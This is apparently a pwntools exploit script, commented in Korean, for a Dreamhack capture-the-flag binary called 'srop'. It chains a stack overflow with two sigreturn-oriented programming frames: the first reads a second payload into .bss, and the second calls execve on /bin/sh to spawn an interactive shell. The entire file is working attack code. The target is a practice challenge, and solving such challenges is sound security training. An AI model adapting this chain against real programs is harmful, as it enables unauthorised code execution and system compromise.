#!/usr/bin/env python3
from pwn import *

# 환경 설정
context.arch = 'x86_64'
# p = remote('host8.dreamhack.games', 16728)
p = process('./srop') # 먼저 로컬에서 테스트하세요!
elf = ELF('./srop')

# 필요한 주소 및 가젯 확보
gadget = next(elf.search(asm('pop rax; syscall')))
syscall = next(elf.search(asm('syscall')))
bss_addr = elf.bss()

# 첫 번째 페이로드 구성 (read를 호출하여 bss에 두 번째 페이로드를 쓰게 함)
frame = SigreturnFrame()
frame.rax = 0        # SYS_read
frame.rdi = 0        # fd = 0
frame.rsi = bss_addr # bss에 저장
frame.rdx = 0x400    # 넉넉하게 입력 받음
frame.rip = syscall
frame.rsp = bss_addr # 스택 포인터를 bss로 전환

payload = b'A'*16 + b'B'*8 # 16(buf) + 8(rbp)
payload += p64(gadget)
payload += p64(15)        # sigreturn 호출
payload += bytes(frame)

# 첫 번째 페이로드 전송
p.send(payload)
print("[+] First payload sent.")

# 두 번째 페이로드 구성 (execve 호출)
frame2 = SigreturnFrame()
frame2.rax = 0x3b          # SYS_execve
frame2.rdi = bss_addr + 0x108 # /bin/sh 문자열 위치
frame2.rsi = 0
frame2.rdx = 0
frame2.rip = syscall
frame2.rsp = bss_addr + 0x500 

rop = p64(gadget) + p64(15) + bytes(frame2) + b'/bin/sh\x00'

# 두 번째 페이로드 전송
p.send(rop)
print("[+] Second payload sent. Getting shell...")

p.interactive()